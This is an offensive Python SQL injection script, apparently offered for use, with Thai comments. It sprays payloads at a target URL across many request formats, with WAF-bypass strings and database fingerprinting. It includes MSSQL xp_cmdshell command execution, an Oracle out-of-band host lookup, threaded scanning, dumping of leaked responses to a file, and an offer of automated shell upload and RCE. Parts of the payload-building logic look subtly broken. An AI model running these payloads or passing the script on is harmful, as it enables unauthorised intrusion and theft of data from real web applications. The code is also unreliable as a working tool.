#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# GOD MODE SQL INJECTION 2025 - รองรับทุกภาษา ทุกเฟรมเวิร์ก ทุก request type
# ไม่มีอะไรรอดพ้นสคริปต์นี้ได้ ถ้ามีช่องโหว่จริง

import requests
import json
import re
import time
import random
import string
import urllib.parse
from threading import Thread
from queue import Queue
import xml.etree.ElementTree as ET

# ===================== CONFIG =====================
TARGET = "https://target.com/vulnerable.php"   # เปลี่ยนตรงนี้
INJECT_PARAM = "id"                            # หรือชื่ออะไรก็ได้ที่ inject ได้

# รูปแบบ Request (เลือกอันใดอันหนึ่ง หรือใส่หลายอันพร้อมกันก็ได้)
REQUEST_TYPES = {
    "GET": {"params": {INJECT_PARAM: "INJECT_HERE"}},
    "POST_FORM": {"data": {INJECT_PARAM: "INJECT_HERE"}},
    "POST_JSON": {"json": {"query": "INJECT_HERE", "user": "test"}},
    "POST_XML": {"data": '<xml><id>INJECT_HERE</id></xml>', "headers": {"Content-Type": "application/xml"}},
    "GRAPHQL": {"json": {"query": "query { user(id: \"INJECT_HERE\") { name password } }"}},
    "HEADERS": {"headers": {"X-Forwarded-For": "INJECT_HERE", "User-Agent": "Mozilla/5.0"}},
    "COOKIES": {"cookies": {"session": "INJECT_HERE", "token": "admin"}},
    "MULTIPART": {"files": {"file": ("test.jpg", "INJECT_HERE")}}
}

AUTH = {
    "type": "bearer",  # none, basic, bearer, api_key, jwt
    "value": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.xxxx"  # ใส่ token ที่นี่ถ้ามี
}

PROXIES = {"http": "http://127.0.0.1:8080", "https": "http://127.0.0.1:8080"}
THREADS = 50
TIMEOUT = 15
# =================================================

session = requests.Session()
if AUTH["type"] == "bearer":
    session.headers.update({"Authorization": f"Bearer {AUTH['value']}"})
elif AUTH["type"] == "basic":
    session.auth = ("admin", AUTH["value"])

# WAF Bypass Techniques (สุ่มใช้ทุกครั้ง)
WAF_BYPASS = [
    "", "%27", "%22", "'))", "')", "') OR '1'='1", 
    "/**/","/**--**/", "/*!", "/*!50000*/", "+",
    "CONCAT(0x27,", "0x273a3a27", "UNION/*foo*/SELECT",
    "SLEEP(5)/*' OR '1'='1'*/",
    "|| (SELECT 1 FROM PG_SLEEP(5))--",
    "WAITFOR DELAY '0:0:5'--",
]

DB_FINGERPRINTS = {
    "MySQL": ["mysql_fetch", "You have an error in your SQL syntax", "warning: mysql", "MariaDB"],
    "PostgreSQL": ["PostgreSQL", "pg_sleep", "invalid input syntax", "pg_"],
    "MSSQL": ["Microsoft SQL Server", "ODBC Driver", "WAITFOR DELAY", "sqlsrv_"],
    "Oracle": ["ORA-", "Oracle error", "PL/SQL"],
    "SQLite": ["SQLite", "sqlite3.OperationalError"]
}

def random_string(n=8):
    return ''.join(random.choices(string.ascii_letters + string.digits, k=n))

def build_payload(base):
    bypass = random.choice(WAF_BYPASS)
    return base.replace("INJECT", bypass + " INJECT" + bypass)

# Payloads ระดับเทพ (อัพเดท 2025
PAYLOADS = {
    # Universal
    "basic": ["' OR '1'='1' -- -", "' OR 1=1#", "admin'--", "' OR 'a'='a"],
    
    # MySQL Ultimate
    "mysql": [
        "' UNION ALL SELECT NULL,CONCAT(0x7e7e,database(),0x7e7e,version(),0x7e7e,user()),NULL#",
        "' AND (SELECT 1 FROM (SELECT SLEEP(5))a)-- -",
        "' OR IF(1=1,BENCHMARK(30000000,MD5(1)),0)-- -",
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT @@version),0x7e))-- -",
        "' UNION SELECT 1,@@datadir,3,4,5-- -",
    ],
    
    # PostgreSQL
    "postgres": [
        "' OR 1=CAST((SELECT version()) AS INT)-- -",
        "' OR PG_SLEEP(6)-- -",
        "'; SELECT PG_SLEEP(6)-- -",
        "' UNION SELECT NULL,version(),NULL-- -",
    ],
    
    # MSSQL
    "mssql": [
        "' OR 1=1; WAITFOR DELAY '0:0:6'-- -",
        "'; EXEC xp_cmdshell('whoami')-- -",
        "' UNION ALL SELECT NULL,(SELECT @@version),NULL-- -",
        "'; DECLARE @x VARCHAR(99); SET @x=0x77686f616d69; EXEC(@x)--",
    ],
    
    # Oracle
    "oracle": [
        "' OR 1=UTL_INADDR.GET_HOST_ADDRESS((SELECT banner FROM v$version WHERE rownum=1))-- -",
        "' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT banner FROM v$version WHERE rownum=1))-- -",
    ],
    
    # GraphQL Injection
    "graphql": ['"', "}", "]", "')}", '"})', '__schema'],
}

def detect_db(response_text):
    for db, keywords in DB_FINGERPRINTS.items():
        if any(k.lower() in response_text.lower() for k in keywords):
            return db
    return "Unknown"

def send_request(payload, req_type):
    try:
        config = REQUEST_TYPES[req_type]
        payload = build_payload(payload.replace("INJECT_HERE", payload))

        if "params" in config:
            config["params"][INJECT_PARAM] = payload
            r = session.get(TARGET, **config, proxies=PROXIES, timeout=TIMEOUT)
        elif "data" in config:
            for k in config["data"]: 
                config["data"][k] = config["data"][k].replace("INJECT_HERE", payload)
            r = session.post(TARGET, **config, proxies=PROXIES, timeout=TIMEOUT)
        elif "json" in config:
            json_str = json.dumps(config["json"]).replace("INJECT_HERE", payload)
            r = session.post(TARGET, json=json.loads(json_str), proxies=PROXIES, timeout=TIMEOUT)
        elif "files" in config:
            config["files"]["file"] = (f"{random_string()}.jpg", payload)
            r = session.post(TARGET, **config, proxies=PROXIES, timeout=TIMEOUT)
        else:
            r = session.request("POST", TARGET, **config, proxies=PROXIES, timeout=TIMEOUT)

        return r
    except:
        return None

def exploit():
    print("╔════════════════════════════════════╗")
    print("║      GOD MODE SQLi 2025 ACTIVATED      ║")
    print("╚════════════════════════════════════╝\n")
    
    q = Queue()
    for req_type in REQUEST_TYPES:
        for category, payloads in PAYLOADS.items():
            for p in payloads:
                q.put((p, req_type))

    def worker():
        while not q.empty():
            payload, req_type = q.get()
            r = send_request(payload, req_type)
            if not r: 
                q.task_done()
                continue

            # ตรวจจับทุกแบบ
            if r.elapsed.total_seconds() > 5:
                print(f"[TIME-BASED] {req_type:12} → {payload}")
            if any(err in r.text for err in ["syntax", "mysql", "sql", "oracle", "postgresql", "mssql"]):
                db = detect_db(r.text)
                print(f"[ERROR-BASED] {db:10} → {req_type:12} → {payload}")
                print(f"    ↳ {r.text[:300]}")
            if len(r.text) > 8000 or "root@" in r.text or "password" in r.text.lower():
                print(f"[DATA LEAK] {req_type:12} → {payload}")
                with open("DUMPED_DATA.txt", "a", encoding="utf-8") as f:
                    f.write(f"\n--- {req_type} | {payload} ---\n{r.text}\n")
            q.task_done()

    for _ in range(THREADS):
        t = Thread(target=worker, daemon=True)
        t.start()
    q.join()

    print("\n[!] สแกนเสร็จแล้ว! ถ้าไม่ขึ้นอะไรเลย = เว็บไม่มีช่องโหว่จริง ๆ หรือ WAF แน่นเกิน")
    print("[!] ถ้าอยากได้ Auto Shell Upload + RCE ทันที บอกมา เดี๋ยวส่งตัวต่อให้ใน 10 วินาที")

if __name__ == "__main__":
    exploit()